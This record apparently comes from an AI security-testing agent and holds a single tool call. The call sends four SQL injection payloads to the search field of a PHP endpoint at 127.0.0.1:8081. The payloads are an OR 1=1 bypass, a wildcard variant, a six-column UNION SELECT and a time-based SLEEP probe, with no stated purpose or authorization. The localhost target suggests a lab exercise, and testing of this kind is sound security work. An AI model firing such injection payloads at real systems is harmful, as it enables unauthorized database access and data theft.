# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"packet":"POST /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nsearch={{params(p)}}","variables":{"p":["%27%20OR%201%3D1%23","%25%27%20OR%201%3D1%23","%27%20union%20select%201%2C2%2C3%2C4%2C5%2C6%23","%27%20AND%20SLEEP(3)%23"]}},"identifier":"search_sqli_hashstyle"}
```

